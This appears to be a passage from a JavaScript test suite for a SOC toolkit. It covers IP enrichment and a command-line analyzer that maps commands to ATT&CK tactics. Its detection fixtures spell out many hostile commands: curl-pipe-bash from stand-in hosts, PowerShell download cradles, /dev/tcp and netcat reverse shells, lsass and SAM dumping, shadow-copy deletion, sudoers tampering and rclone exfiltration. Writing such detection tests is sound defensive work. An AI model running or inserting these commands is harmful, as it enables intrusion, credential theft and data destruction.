    assert.ok(nodes.some((n) => n.id === 'geo_8_8_8_8' && n.type === 'geo'), 'geo node expected');
    assert.ok(nodes.some((n) => n.id === 'asn_15169' && n.type === 'asn'), 'asn node expected');
    assert.ok(edges.some((e) => e.id === 'edge_8.8.8.8_geo' && e.label === 'observed-at'), 'geo edge expected');
    assert.ok(edges.some((e) => e.id === 'edge_8.8.8.8_asn' && e.label === 'belongs-to'), 'asn edge expected');
  });

  await test('IPAddress.to normalize: null/missing fields dropped, null score tolerated', () => {
    const lookup = { success: true, ip: '1.2.3.4', rdns: null, location: { country: 'X' }, asn: { asn: 64512 }, company: { name: null }, is_vpn: true, is_proxy: null, is_tor: false, is_hosting: false };
    const { data, nodes, edges } = normalizeIpAddressTo('1.2.3.4', lookup, null);
    assert.ok(!('rdns' in data), 'null rdns must be dropped');
    assert.ok(!('fraud_score' in data), 'null score must be dropped');
    assert.ok(!('is_proxy' in data), 'null flag must be dropped');
    assert.strictEqual(data.is_vpn, 'true');
    assert.strictEqual(nodes.length, 1, 'only asn node when no city');
    assert.strictEqual(nodes[0].id, 'asn_64512');
    assert.ok(!edges.some((e) => e.id === 'edge_1.2.3.4_geo'), 'no geo edge without geo node');
  });

  await test('IPAddress.to summary: flags become tags, fraud_score fills risk only without AbuseIPDB (real buildIpSummary)', () => {
    const ipto = { provider: 'ipaddressto', status: 'success', data: { is_vpn: 'false', is_proxy: 'true', is_tor: 'false', fraud_score: '82' } };
    let s = buildIpSummary([ipto]);
    assert.strictEqual(s.tags.join(','), 'proxy');
    assert.strictEqual(s.riskScore, 82);
    assert.strictEqual(s.verdict, 'malicious');

    const abuse = { provider: 'abuseipdb', status: 'success', data: { abuseConfidenceScore: 10 } };
    s = buildIpSummary([abuse, ipto]);
    assert.strictEqual(s.riskScore, 10, 'AbuseIPDB score must win');
    assert.strictEqual(s.verdict, 'clean');
    assert.strictEqual(s.tags.join(','), 'proxy', 'flags still tagged when AbuseIPDB present');
  });

  await test('IPAddress.to summary: non-success source is ignored', () => {
    const s = buildIpSummary([{ provider: 'ipaddressto', status: 'error', data: { fraud_score: '99' } }]);
    assert.strictEqual(s.riskScore, 0);
    assert.strictEqual(s.tags.length, 0);
  });
  console.log(' [PASS] IPAddress.to Normalization');

  // ==================== Enrichment grouping (real SOCToolkit methods) ====================
  console.log('\n--- Enrichment Grouping Tests ---');

  await test('normalizeEnrichType: agent types collapse; non-enrichable types return null', () => {
    assert.strictEqual(toolkit.normalizeEnrichType('ip'), 'ip');
    assert.strictEqual(toolkit.normalizeEnrichType('ipv4'), 'ip');
    assert.strictEqual(toolkit.normalizeEnrichType('ipv6'), 'ip');
    assert.strictEqual(toolkit.normalizeEnrichType('sha256'), 'hash');
    assert.strictEqual(toolkit.normalizeEnrichType('md5'), 'hash');
    assert.strictEqual(toolkit.normalizeEnrichType('hash'), 'hash');
    assert.strictEqual(toolkit.normalizeEnrichType('domain'), 'domain');
    assert.strictEqual(toolkit.normalizeEnrichType('url'), 'url');
    assert.strictEqual(toolkit.normalizeEnrichType('email'), null);
    assert.strictEqual(toolkit.normalizeEnrichType('cve'), null);
    assert.strictEqual(toolkit.normalizeEnrichType('mac'), null);
    assert.strictEqual(toolkit.normalizeEnrichType(undefined), null);
  });

  await test('splitEnrichmentCap: caps at 5, dedupes, remainder holds the rest', () => {
    const { queued, remainder } = toolkit.splitEnrichmentCap(
      ['1.1.1.1', '2.2.2.2', '3.3.3.3', '4.4.4.4', '5.5.5.5', '6.6.6.6', '6.6.6.6'], 5);
    assert.strictEqual(queued.length, 5);
    assert.strictEqual(remainder.join(','), '6.6.6.6');
    const empty = toolkit.splitEnrichmentCap([], 5);
    assert.strictEqual(empty.queued.length, 0);
    assert.strictEqual(empty.remainder.length, 0);
    const few = toolkit.splitEnrichmentCap(['a', 'b'], 5);
    assert.strictEqual(few.queued.join(','), 'a,b');
    assert.strictEqual(few.remainder.length, 0);
    assert.strictEqual(toolkit.autoEnrich, false, 'auto-enrich must default to off');
  });

  await test('groupEnrichableByType: groups by agent type, drops non-enrichable', () => {
    const iocs = [
      { category: 'ipv4', value: '1.1.1.1' },
      { category: 'ip', value: '2.2.2.2' },
      { category: 'domain', value: 'a.com' },
      { category: 'domain', value: 'b.com' },
      { category: 'sha256', value: 'd' },
      { category: 'email', value: 'x@y.com' },
      { category: 'cve', value: 'CVE-2024-1234' }
    ];
    const g = toolkit.groupEnrichableByType(iocs);
    assert.strictEqual(g.ip.join(','), '1.1.1.1,2.2.2.2');
    assert.strictEqual(g.domain.join(','), 'a.com,b.com');
    assert.strictEqual(g.hash.join(','), 'd');
    assert.strictEqual(g.email, undefined);
    assert.strictEqual(g.cve, undefined);
  });

  await test('enrichment remainder: _enrichRemaining drains held types and empties the store', () => {
    toolkit._enrichmentRemainder = { ip: ['9.9.9.9'], domain: ['c.com', 'd.com'] };
    toolkit._enrichRemaining();
    assert.strictEqual(Object.keys(toolkit._enrichmentRemainder).length, 0, 'remainder must be drained');
    toolkit._enrichRemaining();
    assert.strictEqual(Object.keys(toolkit._enrichmentRemainder).length, 0, 'draining an empty remainder is a no-op');
  });

  // ==================== Command Line Analyzer (real SOCToolkit rules) ====================
  console.log('\n--- Command Line Analyzer Tests ---');

  await test('cmdline: benign admin commands match nothing', () => {
    for (const text of ['ipconfig /all', 'git status', 'dir C:\\Users', 'echo hello world']) {
      const r = toolkit.analyzeCommandLine(text);
      assert.strictEqual(r.matched.length, 0, `"${text}" should match no rules: ` +
        r.matched.map((m) => m.id).join(','));
      assert.strictEqual(r.observed.length, 0);
      assert.strictEqual(r.summary, 'No known techniques matched. Absence of a match is not evidence of safety.');
    }
  });

  await test('cmdline: encoded PowerShell is listed under Defense evasion', () => {
    const r = toolkit.analyzeCommandLine('powershell -nop -w hidden -encodedcommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA');
    assert.ok(r.matched.some((m) => m.id === 'ps-encodedcommand'), 'encodedcommand rule must fire');
    assert.ok(r.matched.some((m) => m.id === 'ps-stealth-flags'), 'stealth flags rule must fire');
    const evasion = r.groups.find((g) => g.tactic === 'Defense evasion');
    assert.ok(evasion && evasion.hits.some((h) => h.id === 'ps-encodedcommand'), 'encoded command sits under Defense evasion');
  });

  await test('cmdline: caret-split curl|bash is caught after normalization', () => {
    const r = toolkit.analyzeCommandLine('c^u^r^l -s http://evil.example/x.sh | b^a^s^h');
    assert.ok(r.matched.some((m) => m.id === 'curl-pipe-shell'), 'curl|bash must match through carets');
    assert.ok(r.findings.some((f) => /caret/i.test(f.title)), 'caret obfuscation must be reported');
    assert.strictEqual(r.observed[0].id, 'curl-pipe-shell', 'the most notable technique is listed first');
  });

  await test('cmdline: camelCase IEX download cradle is caught', () => {
    const r = toolkit.analyzeCommandLine("iNvOkE-eXpReSsIoN (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')");
    assert.ok(r.matched.some((m) => m.id === 'ps-iex'), 'IEX must match case-insensitively');
    assert.ok(r.matched.some((m) => m.id === 'webclient-download'), 'download cradle must match');
    assert.ok(r.findings.some((f) => /mixed-case/i.test(f.title)), 'mixed-case spelling must be reported');
    const tactics = r.groups.map((g) => g.tactic);
    assert.ok(tactics.includes('Execution') && tactics.includes('Command and control') && tactics.includes('Defense evasion'), tactics.join(','));
  });

  await test('cmdline: certutil staging from TEMP matches two rules', () => {
    const r = toolkit.analyzeCommandLine('certutil -urlcache -f http://evil.example/p.exe %TEMP%\\p.exe');
    assert.ok(r.matched.some((m) => m.id === 'certutil-fetch'));
    assert.ok(r.matched.some((m) => m.id === 'exec-from-userdir'));
    assert.strictEqual(r.matched.find((m) => m.id === 'certutil-fetch').tactic, 'Command and control');
    assert.strictEqual(r.matched.find((m) => m.id === 'exec-from-userdir').tactic, 'Execution');
  });

  await test('cmdline: bash reverse shell via /dev/tcp', () => {
    const r = toolkit.analyzeCommandLine('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1');
    assert.ok(r.matched.some((m) => m.id === 'reverse-shell-tcp'));
    assert.ok(/^Observed: \d+ techniques? \(Reverse shell callback/.test(r.summary), r.summary);
  });

  await test('cmdline: curl|bash is listed first under Execution', () => {
    const r = toolkit.analyzeCommandLine('curl -sSL https://get.evil.example/x | sudo bash');
    assert.ok(r.matched.some((m) => m.id === 'curl-pipe-shell' && m.sev === 'critical'));
    assert.strictEqual(r.observed[0].id, 'curl-pipe-shell');
    assert.strictEqual(r.groups[0].tactic, 'Execution');
  });

  await test('cmdline: schtasks persistence from Public dir', () => {
    const r = toolkit.analyzeCommandLine('schtasks /create /tn upd /tr C:\\Users\\Public\\u.exe /sc onlogon');
    assert.ok(r.matched.some((m) => m.id === 'schtasks-create'));
    const persistence = r.groups.find((g) => g.tactic === 'Persistence');
    assert.ok(persistence && persistence.hits.some((h) => h.id === 'schtasks-create'));
  });

  await test('cmdline: a single technique gives a one-technique summary', () => {
    const r = toolkit.analyzeCommandLine('klist purge');
    assert.ok(r.matched.some((m) => m.id === 'kerberos-purge'));
    assert.strictEqual(r.summary, 'Observed: 1 technique (Kerberos tickets purged)');
    assert.strictEqual(r.groups.map((g) => g.tactic).join(','), 'Defense evasion');
  });

  await test('cmdline: looksLikeCommandLine gates the auto-offer', () => {
    assert.strictEqual(toolkit.looksLikeCommandLine('powershell -command Get-Process'), true);
    assert.strictEqual(toolkit.looksLikeCommandLine('curl http://evil.example/x | bash'), true);
    assert.strictEqual(toolkit.looksLikeCommandLine('c^u^r^l -s http://x'), true);
    assert.strictEqual(toolkit.looksLikeCommandLine('Contact admin@example.com about invoice 42'), false);
    assert.strictEqual(toolkit.looksLikeCommandLine('short'), false);
  });

  await test('cmdline: plain -e flag is not an encoded PowerShell match', () => {
    // 16+ base64 chars after the flag are required, so ordinary -e use stays clean.
    const r = toolkit.analyzeCommandLine('curl -e https://referer.example http://example.com/file');
    assert.ok(!r.matched.some((m) => m.id === 'ps-encodedcommand'),
      'plain -e must not trigger the encodedcommand rule');
  });

  await test('cmdline: finding carries pivot IOCs with OSINT links', () => {
    const r = toolkit.analyzeCommandLine("IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')");
    const cradle = r.matched.find((m) => m.id === 'cradle-combo');
    assert.ok(cradle, 'cradle must match');
    assert.ok(cradle.iocs.some((i) => i.value.includes('evil.example')),
      'URL/domain near the cradle must be attached to the finding: ' + JSON.stringify(cradle.iocs));
    // The links shown are the same ones the IOC rows use.
    const links = toolkit.generateOSINTLinks('evil.example', 'domain');
    assert.ok(links.length >= 3, 'OSINT links must exist for the domain');
  });

  await test('cmdline: UTF-16LE encoded payload is decoded and analyzed', () => {
    const payload = 'iex (New-Object Net.WebClient).DownloadString("http://evil.example/a.ps1")';
    const b64 = Buffer.from(payload, 'utf16le').toString('base64');
    const r = toolkit.analyzeCommandLine('powershell -encodedcommand ' + b64);
    assert.ok(r.findings.some((f) => /Decoded Base64/i.test(f.title)), 'decoded-payload finding must appear');
    assert.ok(r.matched.some((m) => m.id === 'cradle-combo' && /decoded layer/.test(m.via)), 'rules must match through the decoded payload');
    const decoded = r.groups.find((g) => g.tactic === 'Decoded content');
    assert.ok(decoded, 'decoded payload gets its own group');
    assert.strictEqual(r.groups[r.groups.length - 1].tactic, 'Decoded content', 'reading aids sort after techniques');
    assert.ok(!r.observed.some((h) => h.tactic === 'Decoded content'), 'a decoded layer is not counted as a technique');
    assert.ok(r.iocs.some((i) => i.value.includes('evil.example')), 'decoded IOC must reach the pivot list');
  });

  await test('cmdline: plain URL input yields indicators with no findings', () => {
    const r = toolkit.analyzeCommandLine('start http://example.com/page');
    assert.strictEqual(r.matched.length, 0, 'start + URL is not a finding');
    assert.strictEqual(r.observed.length, 0);
    assert.ok(r.iocs.length >= 1, 'URL must still be offered as a pivot');
  });

  // Inert demo blob: documentation-only indicators (example.invalid,
  // 192.0.2.0/24), every technique spelled out once. Pasting it into the
  // analyzer must fire the whole rule bank — a new rule that this blob
  // misses has no fixture and probably no test either.
  const inertCmdlineBlob = [
    'cmd /c powershell -nop -w hidden -encodedcommand ' + Buffer.from('Write-Host "inert demo payload - nothing executes" '.repeat(6).trim(), 'utf16le').toString('base64'),
    'iNvOkE-eXpReSsIoN (New-Object Net.WebClient).DownloadString("http://cdn.example.invalid/p.ps1")',
    '[System.Convert]::FromBase64String("aGVsbG8=")',
    'Invoke-WebRequest http://stage.example.invalid/a.ps1 | iex',
    'iex ("Wr"+"apper")',
    'I`n`voke-Expression demo',
    'certutil -urlcache -f http://stage.example.invalid/p.exe %TEMP%\\p.exe',
    'bitsadmin /transfer j http://stage.example.invalid/j.exe %TEMP%\\j.exe',
    'msiexec /q /i http://stage.example.invalid/m.msi',
    'mshta javascript:window.close',
    'rundll32 javascript:"..\\..\\demo"',
    'rundll32 url.dll,OpenURL http://stage.example.invalid',
    'regsvr32 /i:http://stage.example.invalid/s.sct scrobj.dll',
    'wmic process call create x.exe',
    'installutil /logfile= u.dll',
    'wscript //b //nologo s.js',
    'schtasks /create /tn t /tr %TEMP%\\t.exe /sc onlogon',
    'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v v /d %TEMP%\\v.exe',
    'vssadmin delete shadows /all /quiet',
    'bcdedit /set {default} recoveryenabled no',
    'procdump -ma lsass.exe lsass.dmp',
    'net user svc_backup Passw0rd! /add',
    'whoami /all & systeminfo & net view & tasklist /v & nltest /domain_trusts & dsquery user',
    'klist purge',
    'CuRl -s http://stage.example.invalid/x.sh | sudo bash',
    'wget -qO- http://stage.example.invalid/y.sh | sh',
    'c^u^r^l -s http://stage.example.invalid/z.sh | b^a^s^h',
    'bash -i >& /dev/tcp/192.0.2.10/4444 0>&1',
    'nc -e /bin/sh 192.0.2.10 4444',
    'echo aGVsbG8= | base64 -d | sh',
    'printf 6869 | xxd -r -p | sh',
    "python -c \"import base64;exec(base64.b64decode('aGVsbG8='))\"",
    'chmod +x /tmp/x.sh && /dev/shm/run.sh',
    'crontab -e && systemctl enable demo && cat /etc/rc.local && ls /etc/cron.d/',
    'cat ~/.ssh/id_rsa > /dev/null',
    'curl -s http://stage.example.invalid/b -o /usr/bin/b',
    'history -c ; shred -u ~/.bash_history ; unset HISTFILE',
    'REM ' + Buffer.from('SAMPLE').toString('base64').replace(/=+$/, '').repeat(80),
    'rundll32.exe C:\\Users\\Public\\demo.dll,DllRegisterServer',
    'wevtutil cl Security',
    'ntdsutil "ac i ntds" "ifm" "create full c:\\demo" q q',
    'reg save HKLM\\SAM C:\\demo\\sam.save',
    'Set-MpPreference -DisableRealtimeMonitoring $true',
    'psexec.exe \\\\192.0.2.20 -s cmd.exe',
    'rclone copy C:\\demo mega:demo',
    'mavinject.exe 1234 /INJECTRUNNING C:\\demo\\x.dll',
    'installutil /logfile= /LogToConsole=false /U demo.dll',
    'msbuild.exe C:\\Users\\Public\\demo.xml',
    'net localgroup administrators demo /add',
    'AdFind.exe -f objectcategory=computer',
    'cmdkey /list',
    'icacls C:\\demo /grant Everyone:F',
    'attrib +h +s C:\\demo\\x.exe',
    'fsutil usn deletejournal /d C:',
    "python3 -c \"import pty;pty.spawn('/bin/bash')\"",
    'ssh -R 9000:localhost:22 demo@192.0.2.30',
    'xmrig --donate-level 1 -o stratum+tcp://pool.example.invalid:3333',
    'echo \"demo ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers',
    'echo /tmp/demo.so > /etc/ld.so.preload',
    'export LD_PRELOAD=/tmp/demo.so',
    'chmod u+s /bin/bash',
    'setcap cap_setuid+ep /usr/bin/python3',
    'iptables -F',
    'systemctl stop falcon-sensor',
    'launchctl load ~/Library/LaunchAgents/com.example.demo.plist',
    'xattr -d com.apple.quarantine /tmp/Demo.app',
    'csrutil disable',
    "osascript -e 'do shell script \"id\"'",
    'security dump-keychain -d',
    'dscl . -create /Users/demo',
  ].join('\n');

  await test('cmdline: inert demo blob fires every rule in the bank', () => {
    const r = toolkit.analyzeCommandLine(inertCmdlineBlob);
    const fired = new Set(r.matched.map((m) => m.id));
    const missing = toolkit.CMDLINE_RULES.filter((rule) => !fired.has(rule.id)).map((rule) => rule.id);
    assert.strictEqual(missing.join(','), '', 'rules without a fixture');
    assert.strictEqual(r.verdict, undefined, 'no overall verdict');
    assert.strictEqual(r.score, undefined, 'no overall score');
    assert.ok(r.summary.startsWith(`Observed: ${r.observed.length} techniques (`), r.summary);
    // Groups are ordered by their most notable finding; within a group the
    // internal weight orders hits (critical before high before medium ...).
    const w = toolkit.CMDLINE_SEVERITY_WEIGHT;
    for (const g of r.groups) {
      for (let i = 1; i < g.hits.length; i++) {
        assert.ok((w[g.hits[i - 1].sev] || 0) >= (w[g.hits[i].sev] || 0), `${g.tactic} order`);
      }
    }
    // Every obfuscation finding plus the decoded-payload block.
    for (const title of ['Caret insertion', 'Backtick escaping', 'Mixed-case spelling', 'Decoded Base64 payload']) {
      assert.ok(r.findings.some((f) => f.title.startsWith(title)), title + ' finding missing');
    }
    assert.ok(r.iocs.length >= 5, 'blob must yield pivot indicators');
  });

  await test('cmdline: every rule carries an ATT&CK tactic that matches its technique', () => {
    const TACTICS = new Set(['Execution', 'Persistence', 'Privilege escalation', 'Defense evasion', 'Credential access',
      'Discovery', 'Lateral movement', 'Command and control', 'Exfiltration', 'Impact']);
    for (const rule of toolkit.CMDLINE_RULES) {
      assert.ok(TACTICS.has(rule.tactic), `${rule.id}: tactic "${rule.tactic}"`);
      assert.ok(/^T\d{4}(\.\d{3})?$/.test(rule.mitre), `${rule.id}: technique id`);
    }
    // Spot checks against ATT&CK: technique -> tactic.
    const byId = Object.fromEntries(toolkit.CMDLINE_RULES.map((r) => [r.id, r]));
    assert.strictEqual(byId['schtasks-create'].tactic, 'Persistence');
    assert.strictEqual(byId['lsass-dump'].tactic, 'Credential access');
    assert.strictEqual(byId['certutil-fetch'].tactic, 'Command and control');
    assert.strictEqual(byId['recon-host'].tactic, 'Discovery');
    assert.strictEqual(byId['rclone-exfil'].tactic, 'Exfiltration');
    assert.strictEqual(byId['shadow-delete'].tactic, 'Impact');
    assert.strictEqual(byId['reg-run-key'].mitre, 'T1547.001', 'Run keys are T1547.001 (T1547.010 is Port Monitors)');
  });

  await test('cmdline: findings are grouped by tactic, groups ordered by their most notable finding', () => {
    const r = toolkit.analyzeCommandLine('whoami /all & schtasks /create /tn t /tr C:\\x.exe /sc onlogon & IEX (New-Object Net.WebClient).DownloadString("http://evil.example/a.ps1")');
    const tactics = r.groups.map((g) => g.tactic);
    assert.strictEqual(tactics[0], 'Execution', 'IEX + download (critical) leads: ' + tactics);
    assert.ok(tactics.indexOf('Persistence') < tactics.indexOf('Discovery'), 'high before low: ' + tactics);
    for (const g of r.groups) for (const h of g.hits) assert.strictEqual(h.tactic, g.tactic);
    assert.strictEqual(r.observed[0].id, 'cradle-combo');
  });

  await test('cmdline: rendered output has a summary line and tactic groups, no verdict, score or severity', () => {
    const verdictEl = popup.document.getElementById('cmdLineVerdict');
    const out = popup.document.getElementById('cmdLineResults');
    {
      toolkit._renderCommandLineResults(toolkit.analyzeCommandLine('powershell -nop -w hidden -enc ' + Buffer.from("iex (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')", 'utf16le').toString('base64')));
      const text = (verdictEl.innerHTML + out.innerHTML).replace(/<[^>]+>/g, ' ');
      assert.ok(/Observed: \d+ techniques/.test(verdictEl.innerHTML), verdictEl.innerHTML);
      assert.ok(/class="cmdline-tactic"[^>]*data-tactic="Execution"/.test(out.innerHTML), 'Execution group');
      assert.ok(/data-tactic="Defense evasion"/.test(out.innerHTML), 'Defense evasion group');
      assert.ok(!/\brisk\b|high risk|score \d+\/100|\b(?:critical|high|medium|low)\b(?=\s*<\/span>)/i.test(verdictEl.innerHTML + out.innerHTML), 'no risk, score or severity tags');
      assert.ok(!/cmdline-sev|row-status-chip/.test(verdictEl.innerHTML + out.innerHTML), 'no severity or verdict chip markup');
      assert.ok(!/\b(?:safe|clean)\b/i.test(text.replace(/not evidence of safety/g, '')), 'no own judgment words');
      toolkit._renderCommandLineResults(toolkit.analyzeCommandLine('git status'));
      assert.ok(/No known techniques matched\. Absence of a match is not evidence of safety\./.test(verdictEl.innerHTML));
      assert.ok(/No known techniques matched\. Absence of a match is not evidence of safety\./.test(out.innerHTML));
    }
  });

  console.log(' [PASS] Command Line Analyzer');

  console.log('\nTest Summary:');
  console.log('  Passed:', passed);
  console.log('  Failed:', failed);
  console.log('========================================');

  process.exit(failed > 0 ? 1 : 0);
}

main().catch((e) => {
  console.error('[FAIL] harness load:', e.message);
  process.exit(1);
});
